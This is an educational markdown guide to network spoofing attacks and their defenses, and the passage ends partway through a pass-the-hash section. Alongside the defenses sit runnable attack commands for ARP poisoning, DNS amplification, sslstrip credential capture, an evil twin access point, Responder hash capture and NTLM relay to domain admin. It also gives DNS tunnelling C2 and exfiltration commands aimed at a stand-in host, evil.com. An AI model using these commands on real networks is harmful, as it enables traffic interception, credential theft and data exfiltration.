# The Art of Invisible — Spoofing & Deception in Networks

> "The best attack is the one the victim never questions."

Spoofing is the act of impersonating a trusted identity — an address, device, protocol,
or signal — so that a target accepts malicious traffic or actions as legitimate. No brute
force. No alarm. Just a convincing lie.

---

## Table of Contents

1. [Why Spoofing Works](#why-spoofing-works)
2. [Layer 2 — Data Link Spoofing](#layer-2--data-link-spoofing)
   - MAC Spoofing
   - ARP Spoofing / ARP Poisoning
3. [Layer 3 — Network Spoofing](#layer-3--network-spoofing)
   - IP Spoofing
   - ICMP Redirect Attack
4. [Layer 4 — Transport Spoofing](#layer-4--transport-spoofing)
   - TCP Session Hijacking
   - UDP Spoofing
5. [Layer 7 — Application / Identity Spoofing](#layer-7--application--identity-spoofing)
   - DNS Spoofing / Cache Poisoning
   - DHCP Spoofing
   - HTTP / HTTPS Spoofing (Homograph, Typosquatting)
   - Email Spoofing (From: forgery, SPF/DKIM bypass)
   - Caller ID Spoofing
   - SSL/TLS Spoofing (Fake Certificate, SSLstrip)
6. [Wireless Spoofing](#wireless-spoofing)
   - Evil Twin / Rogue AP
   - Beacon Flooding
   - Deauth + Re-association
7. [Identity & Credential Spoofing](#identity--credential-spoofing)
   - Phishing (visual spoofing)
   - Deepfake / Voice Spoofing
   - Biometric Spoofing
8. [Beyond Spoofing — Closely Related Attacks](#beyond-spoofing--closely-related-attacks)
   - Man-in-the-Middle (MitM)
   - Replay Attack
   - Session Hijacking
   - Downgrade Attack
   - BGP Hijacking
   - VLAN Hopping
   - STP Manipulation
   - Rogue DHCP
   - DNS Rebinding
   - SSRF (Server-Side Request Forgery)
9. [Hands-On Lab Guide](#hands-on-lab-guide)
10. [Detection & Defense Summary](#detection--defense-summary)

---

## Why Spoofing Works

Networks and protocols were designed with availability in mind, not authentication.
Key design decisions that enable spoofing:

| Trust Assumption | Protocol | Exploited By |
|---|---|---|
| "Whoever answers first owns the IP" | ARP | ARP Poisoning |
| "Source IP in a packet is real" | IP | IP Spoofing |
| "My DNS resolver is honest" | DNS | DNS Cache Poisoning |
| "The DHCP server handing me config is mine" | DHCP | Rogue DHCP |
| "The AP with the right SSID is my network" | 802.11 | Evil Twin |
| "The From: address is who sent it" | SMTP | Email Spoofing |

The fix for all of these is *cryptographic authentication* — something most of these
protocols lack by default.

---

## Layer 2 — Data Link Spoofing

### MAC Spoofing

**What it is:** Changing the source MAC address in Ethernet frames to impersonate
another device or bypass MAC-based access control.

**How it works:**
```
Attacker changes NIC MAC → Switch / AP sees attacker as the impersonated device
→ Access control (port security, 802.1X MAC auth) is bypassed
```

**Attack use cases:**
- Bypass MAC filtering on a Wi-Fi network
- Impersonate a device already on a switch port with port security
- Evade network monitoring tied to MAC addresses

**Hands-on (Linux):**
```bash
# Check current MAC
ip link show eth0

# Bring interface down
sudo ip link set eth0 down

# Change MAC
sudo ip link set eth0 address AA:BB:CC:DD:EE:FF

# Bring back up
sudo ip link set eth0 up

# Verify
ip link show eth0
```

**Defense:**
- 802.1X port-based authentication (certificate, not just MAC)
- Dynamic ARP Inspection (DAI) cross-checks MAC against IP
- DHCP snooping binding table

---

### ARP Spoofing / ARP Poisoning

**What it is:** Sending unsolicited (gratuitous) ARP replies that map the attacker's
MAC address to a legitimate IP, poisoning the ARP cache of one or more hosts.

**How it works:**
```
Host A wants to talk to Gateway (192.168.1.1)
Attacker sends: "192.168.1.1 is at AA:BB:CC:DD:EE:FF (my MAC)"
Host A updates ARP cache → all traffic to gateway flows through attacker
```

This is the classic **MitM setup** at Layer 2.

**Attack flow:**
```
Attacker → ARP Reply to Host A: "Gateway IP = Attacker MAC"
Attacker → ARP Reply to Gateway: "Host A IP = Attacker MAC"
Result: bidirectional traffic flows through attacker (full MitM)
```

**Hands-on (using arpspoof / scapy):**
```bash
# Enable IP forwarding so traffic passes through (MitM, not DoS)
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward

# Poison Host A's cache (tell A that gateway's IP = our MAC)
sudo arpspoof -i eth0 -t 192.168.1.10 192.168.1.1

# Poison Gateway's cache (tell gateway that A's IP = our MAC)
sudo arpspoof -i eth0 -t 192.168.1.1 192.168.1.10
```

```python
# Using Scapy
from scapy.all import *

def arp_poison(target_ip, spoof_ip, iface="eth0"):
    target_mac = getmacbyip(target_ip)
    pkt = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    send(pkt, iface=iface, verbose=False)
```

**Defense:**
- **Dynamic ARP Inspection (DAI)** on Cisco switches
- Static ARP entries for critical hosts (gateway)
- XArp or arpwatch for detection
- VLAN segmentation limits blast radius

---

## Layer 3 — Network Spoofing

### IP Spoofing

**What it is:** Crafting packets with a forged source IP address to hide the attacker's
identity, reflect/amplify traffic onto a victim, or bypass IP-based access controls.

**How it works:**
```
Attacker sends packet with Source IP = Victim's IP → Servers reply to Victim
→ Victim gets flooded (amplification DDoS)
OR
Attacker uses trusted internal IP to bypass ACL rules
```

**Types:**
| Type | Purpose |
|---|---|
| Blind spoofing | Send packets without seeing replies (DDoS, trust exploitation) |
| Non-blind spoofing | On the same subnet, attacker can see replies (session hijack) |
| Reflected/Amplified DDoS | Spoof victim IP, send to amplifier (DNS, NTP, SSDP) |

**Hands-on (Scapy):**
```python
from scapy.all import *

# Craft a packet with spoofed source IP
pkt = IP(src="10.0.0.1", dst="192.168.1.100") / ICMP()
send(pkt)

# DNS amplification skeleton (educational)
pkt = IP(src="VICTIM_IP", dst="OPEN_RESOLVER") / UDP(dport=53) / \
      DNS(rd=1, qd=DNSQR(qname=".", qtype="ANY"))
send(pkt)
```

**Defense:**
- **BCP38 / uRPF** (unicast Reverse Path Forwarding) on routers — drops packets
  whose source IP is not reachable via the inbound interface
- Egress filtering at network edge
- Rate limiting DNS/NTP ANY queries

---

### ICMP Redirect Attack

**What it is:** An attacker sends a forged ICMP Redirect message to a host, convincing
it to send traffic through the attacker's machine instead of the real gateway.

**How it works:**
```
Attacker → ICMP Redirect to Host: "Better route to X is through 10.0.0.99 (me)"
Host updates routing table → traffic rerouted through attacker
```

**Defense:**
- Disable ICMP Redirect acceptance on hosts (`net.ipv4.conf.all.accept_redirects = 0`)
- Monitor for unexpected ICMP Redirect messages

---

## Layer 4 — Transport Spoofing

### TCP Session Hijacking

**What it is:** Injecting data into an established TCP connection by spoofing one side's
IP and predicting or sniffing the sequence number.

**How it works:**
```
Attacker sniffs TCP sequence numbers from an active session
→ Sends forged TCP segment with correct src IP, src port, seq number
→ Server accepts it as legitimate traffic from the client
```

**Requires:** Network-level visibility (same subnet, or prior ARP poison)

**Hands-on sketch (Scapy):**
```python
from scapy.all import *

# After sniffing seq/ack numbers from an active session:
pkt = IP(src="CLIENT_IP", dst="SERVER_IP") / \
      TCP(sport=CLIENT_PORT, dport=SERVER_PORT,
          flags="PA", seq=SNIFFED_SEQ, ack=SNIFFED_ACK) / \
      Raw(load="injected data\n")
send(pkt)
```

**Defense:**
- Encrypt sessions (SSH, TLS) — sequence number guessing useless without plaintext
- TCP timestamps + randomized ISNs
- Stateful firewalls

---

### UDP Spoofing

**What it is:** Since UDP is connectionless and stateless, source IP forgery is trivial.
Used for amplification DDoS and service abuse.

**Common vectors:** DNS, NTP, SSDP, Memcached amplification.

**Amplification factor examples:**
| Protocol | Amplification |
|---|---|
| DNS ANY query | ~28–54x |
| NTP monlist | ~556x |
| Memcached | ~51,000x |

---

## Layer 7 — Application / Identity Spoofing

### DNS Spoofing / Cache Poisoning

**What it is:** Injecting forged DNS responses into a resolver's cache so victims
resolve a domain to the attacker's IP.

**Classic Kaminsky Attack (2008):**
```
Attacker floods resolver with forged DNS replies for a subdomain
→ Races to match the transaction ID (16-bit, ~65535 possibilities)
→ Once poisoned, all clients of that resolver go to attacker's IP
```

**Hands-on (local test with dnschef):**
```bash
# Intercept DNS and redirect example.com to your machine
sudo dnschef --fakeip 192.168.1.99 --fakedomains example.com --interface 0.0.0.0
```

**Defense:**
- **DNSSEC** — cryptographically signs DNS records
- DNS over HTTPS (DoH) / DNS over TLS (DoT)
- Source port randomization (Kaminsky mitigation)
- 0x20 encoding

---

### DHCP Spoofing

**What it is:** A rogue DHCP server on the network responds to DHCP Discover messages
before the legitimate server, handing out attacker-controlled gateway/DNS addresses.

**Attack flow:**
```
Client broadcasts DHCP Discover
Rogue server responds faster → Client gets:
  - Attacker's IP as default gateway  → all traffic through attacker
  - Attacker's IP as DNS server       → DNS hijacking
```

**Hands-on (using yersinia or scapy):**
```bash
# Using yersinia (interactive mode)
sudo yersinia -G   # GUI mode, select DHCP attack
```

**Defense:**
- **DHCP Snooping** on Cisco switches — only trusted ports can send DHCP offers
- Dynamic ARP Inspection (builds on snooping binding table)

---

### HTTP / HTTPS Spoofing

**Homograph Attack:** Register a domain using lookalike Unicode characters
(е = Cyrillic е, looks identical to Latin e). The URL looks correct but resolves to
attacker's server.

**Typosquatting:** Register `g00gle.com`, `amaz0n.com` — users mistype and land on
the fake site.

**SSLstrip:** Downgrade HTTPS → HTTP transparently, capturing credentials in plaintext.
(Requires MitM position.)

```bash
# SSLstrip classic usage (after ARP poison + iptables redirect)
sudo iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 10000
sudo sslstrip -l 10000
```

**Defense:**
- HSTS (HTTP Strict Transport Security) + HSTS Preload list
- Certificate Transparency logs
- Browser IDN display rules

---

### Email Spoofing

**What it is:** Forging the `From:` header in an email to impersonate a trusted sender.
SMTP has no built-in authentication.

**Headers that can be forged:**
- `From:` — displayed to user
- `Reply-To:` — where replies go
- `Return-Path:` — bounce address

**Authentication mechanisms (defenses built into DNS):**
| Mechanism | What it does |
|---|---|
| **SPF** | Lists IPs allowed to send for the domain |
| **DKIM** | Cryptographically signs the email body/headers |
| **DMARC** | Policy: what to do if SPF/DKIM fail (reject, quarantine, none) |

**Hands-on test:**
```bash
# Send a spoofed test email (use only on domains you own)
swaks --to target@example.com \
      --from ceo@yourcompany.com \
      --server mail.yourcompany.com \
      --body "Test spoofed email"
```

**Defense:** SPF + DKIM + DMARC with `p=reject` policy.

---

### Caller ID Spoofing

**What it is:** VoIP protocols (SIP) allow arbitrary caller ID. Attackers impersonate
banks, government, or internal extensions.

**Tool:** SIPvicious, spoofed VoIP providers.

**Defense:** STIR/SHAKEN framework (call authentication in carrier networks).

---

### SSL/TLS Spoofing

**What it is:** Presenting a fake or mis-issued certificate to intercept TLS traffic.

**Methods:**
- Fake CA cert installed on victim machine (corporate proxy abuse / malware)
- Homograph domain with valid Let's Encrypt cert
- SSLstrip (downgrades to HTTP)

**Defense:**
- Certificate Pinning
- Certificate Transparency (CT) logs monitoring
- HSTS Preload

---

## Wireless Spoofing

### Evil Twin / Rogue Access Point

**What it is:** An attacker creates a Wi-Fi AP with the same SSID (and optionally BSSID)
as a legitimate network. Clients connect to it, often automatically.

**Attack flow:**
```
Attacker broadcasts: SSID = "CoffeeShop_Free"
Client connects (often auto-reconnects) → attacker captures all traffic
Attacker can serve fake portal, strip HTTPS, steal credentials
```

**Hands-on (hostapd + dnsmasq):**
```bash
# hostapd.conf (rogue AP config)
interface=wlan0
driver=nl80211
ssid=TargetSSID
hw_mode=g
channel=6
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0

# Start rogue AP
sudo hostapd hostapd.conf &

# DHCP for clients
sudo dnsmasq --interface=wlan0 --dhcp-range=10.0.0.10,10.0.0.50,12h \
             --dhcp-option=3,10.0.0.1 --dhcp-option=6,10.0.0.1 --no-daemon
```

**Defense:**
- 802.1X / WPA3-Enterprise (certificate-based)
- Wireless IDS (detect rogue APs by BSSID/signal anomaly)
- Avoid auto-connecting to open networks

---

### Deauth + Re-association

**What it is:** Send forged 802.11 Deauthentication frames to disconnect a client from
the legitimate AP, forcing it to reconnect — to your Evil Twin.

```bash
# Deauth client from real AP (aireplay-ng)
sudo aireplay-ng --deauth 0 -a BSSID_OF_REAL_AP -c CLIENT_MAC wlan0mon
```

**Defense:** 802.11w (Management Frame Protection — MFP) makes deauth frames signed.

---

## Identity & Credential Spoofing

### Phishing (Visual Spoofing)

Cloning a legitimate login page pixel-for-pixel and hosting it on a lookalike domain.
The URL is the only difference — and users rarely check carefully.

**Tool:** GoPhish (phishing simulation platform), SET (Social Engineering Toolkit).

---

### Deepfake / Voice Spoofing

Synthesized audio or video of a trusted individual — used in CEO fraud (BEC),
vishing (voice phishing), and bypassing voice-based authentication.

**Real-world cases:** Finance teams wired millions after receiving "CEO" audio calls
generated by AI voice cloning.

---

### Biometric Spoofing

- **Face ID bypass:** 3D-printed face, high-res photo
- **Fingerprint spoofing:** Lifted print → gelatin mold
- **Defense:** Liveness detection (blink, motion, IR depth sensors)

---

## Beyond Spoofing — Closely Related Attacks

These attacks either depend on spoofing as a prerequisite, extend it, or achieve
similar deception at a different layer.

---

### Man-in-the-Middle (MitM)

**What it is:** The attacker positions themselves between two communicating parties,
relaying (and potentially modifying) traffic. Spoofing (ARP, DNS, DHCP, Evil Twin)
is the most common setup mechanism.

```
Client ←→ [Attacker] ←→ Server
```

**Tools:** Bettercap, mitmproxy, Ettercap.

```bash
# Bettercap: ARP spoof + HTTP proxy in one
sudo bettercap -iface eth0 -eval "net.probe on; arp.spoof on; http.proxy on"
```

---

### Replay Attack

**What it is:** Capturing a legitimate authentication token / credential and re-sending
it later to gain access, without ever knowing the plaintext.

```
Attacker captures: "LOGIN token=abc123"
Later replays: "LOGIN token=abc123" → server accepts
```

**Defense:** Nonces, timestamps, challenge-response (CHAP, Kerberos tickets with
short lifetimes).

---

### Session Hijacking

**What it is:** Stealing a session cookie (via XSS, network sniffing, or MitM) and
using it to impersonate an authenticated user without their credentials.

**Tool:** Hamster + Ferret (classic sidestealing), or Bettercap with cookie capture.

**Defense:** `HttpOnly` + `Secure` + `SameSite=Strict` cookie flags. TLS everywhere.

---

### Downgrade Attack

**What it is:** Forcing a protocol negotiation to fall back to a weaker version
(TLS 1.0, MD5, export-grade crypto) that the attacker can break.

**Famous examples:**
- **POODLE** (SSL 3.0 downgrade)
- **BEAST** (TLS 1.0 CBC)
- **FREAK** (export RSA keys)
- **LOGJAM** (512-bit DH)

**Defense:** Disable legacy protocol versions. TLS 1.2 minimum; TLS 1.3 preferred.

---

### BGP Hijacking

**What it is:** Announcing more-specific or shorter-AS-path routes for IP prefixes the
attacker doesn't own. All internet traffic for those prefixes gets rerouted.

**Real cases:**
- 2010: China Telecom hijacked ~15% of internet traffic for 18 minutes
- 2018: MyEtherWallet DNS hijacked via BGP route hijack of Amazon Route 53

**Defense:** RPKI (Resource Public Key Infrastructure) — cryptographically validates
BGP route origins. BGPsec for path validation.

---

### VLAN Hopping

**What it is:** An attacker on one VLAN sends traffic into another VLAN without
authorization, by exploiting trunk negotiation.

**Methods:**
1. **Switch Spoofing:** Attacker port negotiates a trunk link (DTP) → sees all VLANs
2. **Double Tagging:** Attacker sends frame with two 802.1Q tags; outer tag stripped by
   first switch, inner tag sends frame into target VLAN

```
Attacker frame: [Outer Tag: VLAN 1] [Inner Tag: VLAN 10] [Payload]
Switch 1 strips outer tag → forwards to VLAN 10 trunk
Switch 2 sees VLAN 10 → delivers to victim
```

**Defense:**
- Disable DTP: `switchport nonegotiate`
- Set native VLAN to unused VLAN: `switchport trunk native vlan 999`
- Prune VLANs from trunks: only carry needed VLANs

---

### STP Manipulation

**What it is:** Sending forged BPDU (Bridge Protocol Data Unit) frames to become the
root bridge in the Spanning Tree topology, forcing all traffic to flow through the
attacker's switch.

```
Attacker sends BPDU with Bridge Priority = 0 → elected root bridge
→ topology reconverges → attacker is on the forwarding path for all inter-switch traffic
```

**Defense:**
- **BPDU Guard:** Shut down ports that receive BPDUs (should not apply to access ports)
- **Root Guard:** Prevent a port from becoming root bridge uplink

---

### Rogue DHCP

Similar to DHCP Spoofing but emphasizes infrastructure persistence — a physical or
virtual device planted on the network that continuously serves DHCP to new clients.

**Defense:** DHCP Snooping with trusted port whitelist.

---

### DNS Rebinding

**What it is:** A web attacker changes a domain's DNS TTL to near-zero, then
re-resolves it to an internal IP (e.g., 192.168.1.1). The victim's browser then
makes requests to the attacker's domain, which now resolves to internal resources.

```
Step 1: victim.browser → DNS query → attacker controls DNS → returns attacker IP
Step 2: attacker DNS TTL expires
Step 3: attacker DNS now returns 192.168.1.1
Step 4: victim.browser same-origin-policy passes → browser requests internal router
Step 5: attacker's JS reads internal router admin page
```

**Defense:**
- DNS rebinding protection in resolvers (block private IPs in public DNS responses)
- Router admin interfaces: check `Host:` header, require authentication

---

### SSRF (Server-Side Request Forgery)

**What it is:** Tricking a server into making HTTP requests on the attacker's behalf
to internal services — effectively spoofing the server's identity to bypass firewalls.

```
Attacker → Server: "Fetch this URL: http://169.254.169.254/latest/meta-data/"
Server → AWS metadata endpoint (thinks it's a local request) → returns cloud credentials
Attacker reads credentials from server response
```

**Defense:**
- Block requests to private/loopback ranges from application logic
- Use allow-lists for outbound requests
- IMDSv2 (AWS) requires session tokens, blocking naive SSRF

---

## Hands-On Lab Guide

### Lab 1 — ARP Spoofing + Traffic Interception

**Goal:** Position yourself as MitM between two hosts, capture HTTP traffic.

**Setup:** GNS3 / VirtualBox: Attacker (Kali), Victim, Gateway (all on same subnet)

```bash
# 1. Enable IP forwarding
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward

# 2. ARP poison both directions
sudo arpspoof -i eth0 -t VICTIM_IP GATEWAY_IP &
sudo arpspoof -i eth0 -t GATEWAY_IP VICTIM_IP &

# 3. Capture traffic
sudo wireshark &
# Filter: http || ftp || telnet

# 4. Cleanup (restore ARP tables)
kill %1 %2
echo 0 | sudo tee /proc/sys/net/ipv4/ip_forward
```

---

### Lab 2 — DHCP Starvation + Rogue DHCP

**Goal:** Exhaust legitimate DHCP pool, then serve attacker-controlled config.

```bash
# Step 1: DHCP starvation (flood with DISCOVER requests, each with different MAC)
sudo yersinia dhcp -attack 1   # flood mode

# Step 2: Once pool is exhausted, start rogue DHCP
sudo dnsmasq --interface eth0 \
             --dhcp-range=192.168.1.100,192.168.1.200,12h \
             --dhcp-option=3,192.168.1.99 \
             --dhcp-option=6,192.168.1.99 \
             --no-daemon
```

---

### Lab 3 — DNS Spoofing (Local Redirect)

**Goal:** Redirect DNS queries for a target domain to your machine.

```bash
# Using dnschef
sudo dnschef --fakeip 192.168.1.99 --fakedomains targetsite.com --interface 0.0.0.0

# Verify from victim
nslookup targetsite.com ATTACKER_IP
# Should return 192.168.1.99
```

---

### Lab 4 — Evil Twin AP

**Goal:** Create a rogue AP with same SSID as target. Capture client traffic.

```bash
# Put card in monitor mode
sudo airmon-ng start wlan0

# Scan for target SSID
sudo airodump-ng wlan0mon

# Deauth clients from real AP
sudo aireplay-ng --deauth 0 -a TARGET_BSSID wlan0mon

# Start evil twin (see hostapd config in Wireless Spoofing section above)
sudo hostapd /etc/hostapd/evil-twin.conf
```

---

### Lab 5 — SSLstrip (HTTP Downgrade)

**Goal:** Strip HTTPS from a victim's browser session and capture credentials.

```bash
# Prerequisite: ARP spoof the victim first (Lab 1)

# Redirect port 80 to sslstrip
sudo iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 10000

# Start sslstrip
sudo sslstrip -l 10000 -w sslstrip.log

# Monitor log
tail -f sslstrip.log | grep -i "password\|user\|login"

# Cleanup
sudo iptables -t nat -F
```

---

### Lab 6 — STP Root Bridge Takeover (GNS3)

**Goal:** Become root bridge in a multi-switch topology.

```bash
# On attacker Linux box with scapy:
from scapy.all import *

# Craft BPDU with priority 0 (lowest = best)
bpdu = Ether(dst="01:80:c2:00:00:00") / \
       LLC() / STP(rootid=0, rootmac="attacker_mac", bridgeid=0)
sendp(bpdu, iface="eth0", loop=1, inter=2)
```

Then watch `show spanning-tree` on switches — the topology reconverges toward attacker.

---

## Detection & Defense Summary

| Attack | Detection | Defense |
|---|---|---|
| MAC Spoofing | 802.1X logs, ARP table anomalies | 802.1X, Port Security |
| ARP Spoofing | XArp, arpwatch, DAI logs | Dynamic ARP Inspection |
| IP Spoofing | Netflow asymmetry, uRPF drops | BCP38, uRPF, egress filter |
| DNS Spoofing | DNS traffic analysis, DNSSEC validation failure | DNSSEC, DoH, DoT |
| DHCP Spoofing | DHCP Snooping logs, rogue server alerts | DHCP Snooping |
| Evil Twin | WIDS channel/BSSID anomalies | 802.1X/WPA3-Enterprise |
| SSL Spoofing | CT log monitor, cert mismatch alerts | HSTS Preload, cert pinning |
| Email Spoofing | DMARC aggregate reports | SPF + DKIM + DMARC reject |
| BGP Hijacking | BGPmon, RIPE RIS anomaly detection | RPKI, BGPsec |
| VLAN Hopping | Switch port anomaly, trunk negotiation logs | Disable DTP, prune VLANs |
| STP Attack | Unexpected topology change, BPDU source | BPDU Guard, Root Guard |
| Session Hijack | Concurrent session alerts, geo anomaly | TLS, Secure cookies, MFA |
| Replay Attack | Duplicate nonce/token detection | Nonces, timestamps, Kerberos |
| SSRF | WAF outbound rules, internal request logs | Allow-list outbound, IMDSv2 |
| DNS Rebinding | DNS response monitoring for private IPs | Resolver-level protection |

---

> **Mindset:** Every spoofing attack exploits trust without authentication. The defense
> is always the same at its core: *prove identity cryptographically, then trust.*
> SPF/DKIM for email. DNSSEC for DNS. 802.1X for ports. TLS for transport. RPKI for BGP.
> Where you can't add crypto, monitor for anomalies and limit blast radius.


---

---

# Part 2 — What The Project Reveals You Should Add Next

> This section is a cross-reference audit of `the_art_of_invisible.md` against the full
> project library: `osi-attacks-map.md`, `network_security_engineer.md`, `complete-cyber.md`,
> `missing-gaps.md`, the CCNP Security trilogy, kali-logical-order guides, OT/SCADA files,
> and the Network Automation series.
>
> Every topic below is either missing from this file, exists only as a name-drop elsewhere,
> or is a natural next depth layer that the other guides assume you understand.

---

## Gap 1 — The Full Kill Chain (Attack Lifecycle)

The file covers individual techniques but never shows how they chain together into a real
intrusion. The `osi-attacks-map.md` and `network_security_engineer.md` both use the
**Cyber Kill Chain** and **MITRE ATT&CK** as the organizing framework — this file should too.

### Cyber Kill Chain (Lockheed Martin)

```
1. Reconnaissance    → passive OSINT, active scanning (nmap, Shodan)
2. Weaponization     → build payload (msfvenom, macro, trojanized installer)
3. Delivery          → phishing email, watering hole, USB drop
4. Exploitation      → code execution (CVE, misconfigured service)
5. Installation      → persistence (cron, registry, service, rootkit)
6. C2                → reverse shell, beaconing, DNS tunneling
7. Actions on Obj.   → data exfil, lateral movement, ransomware, wiper
```

**Where spoofing fits:** Delivery (email spoofing, Evil Twin), Exploitation (ARP/DNS to
redirect to exploit server), C2 (DNS tunneling, IP spoofing to hide C2 origin).

---

### MITRE ATT&CK — Spoofing Techniques by Tactic

| Tactic | Technique ID | Technique Name | Maps to this file |
|---|---|---|---|
| Initial Access | T1566 | Phishing | Email Spoofing, Phishing section |
| Initial Access | T1566.002 | Spearphishing Link | Homograph / typosquatting |
| Credential Access | T1557 | Adversary-in-the-Middle | ARP Spoofing, Evil Twin |
| Credential Access | T1557.001 | LLMNR/NBT-NS Poisoning | *New — see below* |
| Defense Evasion | T1036 | Masquerading | MAC Spoofing, IP Spoofing |
| Lateral Movement | T1550.002 | Pass the Hash | *New — see below* |
| Command & Control | T1071 | App Layer Protocol | DNS Tunneling *New* |
| Command & Control | T1095 | Non-Application Layer Protocol | ICMP Tunneling *New* |
| Exfiltration | T1048 | Exfil Over Alternative Protocol | DNS Exfil *New* |

---

## Gap 2 — LLMNR / NBT-NS Poisoning (T1557.001)

**Missing from the file entirely.** The `network_security_engineer.md` and `osi-attacks-map.md`
both reference this as a critical Windows network attack.

### What it is

Link-Local Multicast Name Resolution (LLMNR) and NetBIOS Name Service (NBT-NS) are Windows
fallback name resolution protocols. When DNS fails to resolve a name, Windows broadcasts
LLMNR/NBT-NS queries to the local segment asking "who has \\SERVER?". Any host on the
segment can respond.

### Attack flow

```
Windows client: "DNS failed for \\fileserver — broadcasting LLMNR query"
Attacker: "That's me! \\fileserver is at my IP — send credentials"
Windows client: Sends NTLMv2 challenge-response authentication to attacker
Attacker: Captures NTLMv2 hash → offline crack with hashcat
```

### Hands-on (Responder)

```bash
# Start Responder to poison LLMNR, NBT-NS, and MDNS
sudo responder -I eth0 -rdw

# Responder poisons:
# LLMNR (UDP 5355)
# NBT-NS (UDP 137)
# mDNS (UDP 5353)
# Also spins up fake SMB, HTTP, FTP, LDAP servers to capture hashes

# Captured hashes appear as:
# [SMB] NTLMv2-SSP Client   : 192.168.1.50
# [SMB] NTLMv2-SSP Username : DOMAIN\user
# [SMB] NTLMv2-SSP Hash     : user::DOMAIN:...

# Crack offline
hashcat -m 5600 captured.txt /usr/share/wordlists/rockyou.txt
```

### Defense

- Disable LLMNR via GPO: `Computer Config → Admin Templates → Network → DNS Client → Turn off multicast name resolution → Enabled`
- Disable NBT-NS: NIC properties → IPv4 → Advanced → WINS → Disable NetBIOS over TCP/IP
- Network segmentation (attacker must be on same L2 segment)
- Enable SMB signing (prevents relay even if hash is captured)

---

## Gap 3 — NTLM Relay Attack

Extends LLMNR poisoning. Instead of cracking the captured hash, relay it in real time to
authenticate to another service on the network.

```
Victim → [NTLMv2 auth] → Attacker (Responder or ntlmrelayx)
Attacker relays that auth to → Domain Controller / SMB share / LDAP
Result: attacker authenticated as the victim, without cracking anything
```

### Hands-on (ntlmrelayx)

```bash
# Target: relay to domain controller's SMB
sudo ntlmrelayx.py -t smb://DOMAIN_CONTROLLER_IP -smb2support

# Or dump SAM hashes on successful relay
sudo ntlmrelayx.py -t smb://TARGET_IP -smb2support --no-http-server

# Or relay to LDAP to create a new domain admin account
sudo ntlmrelayx.py -t ldap://DC_IP --escalate-user lowpriv_user
```

**Defense:** SMB signing (mandatory), EPA (Extended Protection for Auth) for HTTP, LDAP
signing + channel binding, disable NTLMv1.

---

## Gap 4 — IPv6 Spoofing & Rogue Router Advertisement (RA)

**Referenced in `osi-attacks-map.md` Part 3 but absent from this file.** IPv6 replaces
broadcast with multicast and replaces ARP with Neighbor Discovery Protocol (NDP). NDP has
the same no-authentication problem — and adds a new attack surface.

### Rogue Router Advertisement (Rogue RA)

IPv6 hosts auto-configure their default gateway from Router Advertisement messages (ICMPv6
Type 134). Any host can send a fake RA and become the default gateway for the entire segment.

```
Attacker sends: ICMPv6 RA — "I am the router, prefix = 2001:db8::/64, gateway = my MAC"
All IPv6 hosts auto-configure → all IPv6 traffic routes through attacker
```

### Hands-on

```bash
# Using fake_router6 (thc-ipv6 toolkit)
sudo fake_router6 eth0 2001:db8:1::/64

# Or using scapy
from scapy.all import *
ra = Ether(dst="33:33:00:00:00:01") / \
     IPv6(dst="ff02::1") / \
     ICMPv6ND_RA() / \
     ICMPv6NDOptPrefixInfo(prefix="2001:db8:1::", prefixlen=64)
sendp(ra, iface="eth0", loop=1, inter=5)
```

### NDP Spoofing (the IPv6 ARP)

```bash
# Poison a specific host's neighbor cache (IPv6 equivalent of ARP poisoning)
sudo parasite6 eth0
```

### Defense

- **RA Guard** (Cisco switch): `ipv6 nd raguard policy RAGUARD_POL` — drops RA frames
  from non-router ports
- **DHCPv6 Guard**: validates DHCPv6 server messages
- **IPv6 SEND** (cryptographically signed NDP): rarely deployed but strongest defense
- `ipv6 snooping` on Cisco switches builds a binding table (IPv6 equivalent of DHCP snooping)

---

## Gap 5 — DNS Tunneling (C2 & Exfiltration)

**Completely absent.** `network_security_engineer.md` Section 3B and the `osi-attacks-map.md`
Part 7 both flag this as a critical exfiltration vector that bypasses most firewalls because
DNS (UDP 53) is almost never blocked outbound.

### How it works

```
Attacker controls: evil.com (and its authoritative DNS server)
Victim has DNS egress allowed (almost always)

Attacker encodes data as subdomains:
  GET /secret/file → dGVzdGluZ3NlY3JldA==.evil.com (base64 in label)
  Victim's resolver queries attacker's NS server
  Attacker's NS server responds with encoded command
```

### Hands-on (iodine / dnscat2)

```bash
# Server side (attacker controls evil.com DNS)
iodined -f -c -P secretpass 10.0.0.1 tunnel.evil.com

# Client side (inside the victim network)
iodine -f -P secretpass tunnel.evil.com
# → creates a tun0 interface tunneling IP over DNS queries

# dnscat2 (C2 over DNS, easier to set up)
# Server
ruby dnscat2.rb --dns "domain=tunnel.evil.com,host=0.0.0.0" --no-cache

# Client (on victim)
./dnscat --dns domain=tunnel.evil.com
```

### Detection signatures

- DNS query length > 50 characters for a single label
- High query volume to a single external domain (> 100 queries/min)
- TXT/NULL/CNAME query types from workstations (unusual)
- Low TTL responses (< 60s) from external domains
- DNS responses with unusually large payloads

### Defense

- DNS firewall / RPZ (Response Policy Zone) — block known C2 domains
- DNS traffic analysis (Cisco Umbrella, Infoblox)
- Block outbound DNS to all resolvers except your own
- Alert on DNS query length anomalies (Splunk: `| where len(query) > 50`)

---

## Gap 6 — ICMP Tunneling

Similar concept to DNS tunneling but uses ICMP Echo (ping) packets as the covert channel.
ICMP is frequently permitted through firewalls because "it's just ping."

```bash
# ptunnel-ng (ICMP tunnel)
# Server (attacker)
sudo ptunnel-ng -x secretpass

# Client (victim, tunnels TCP through ICMP)
sudo ptunnel-ng -p ATTACKER_IP -lp 8080 -da DEST_IP -dp 22 -x secretpass
# Now: ssh localhost -p 8080  → SSH over ICMP to destination
```

**Detection:** ICMP payload > 64 bytes, ICMP flood to a single destination, ICMP replies
with no corresponding request.

**Defense:** Block outbound ICMP at perimeter (or rate-limit), inspect ICMP payload size.

---

## Gap 7 — Pass the Hash (PtH) & Pass the Ticket (PtT)

**Referenced in MITRE ATT&CK T1550.** These are the post-exploitation sibling of spoofing
— you are impersonating an identity without knowing the plaintext credential.

### Pass the Hash

Windows NTLM authentication accepts the hash directly — you don't need to crack it.

```bash
# Using crackmapexec (CrackMapExec)
crackmapexec smb TARGET_IP -u Administrator -H NTLM_HASH --local-auth

# Using Impacket's psexec
impacket-psexec Administrator@TARGET_IP -hashes :NTLM_HASH

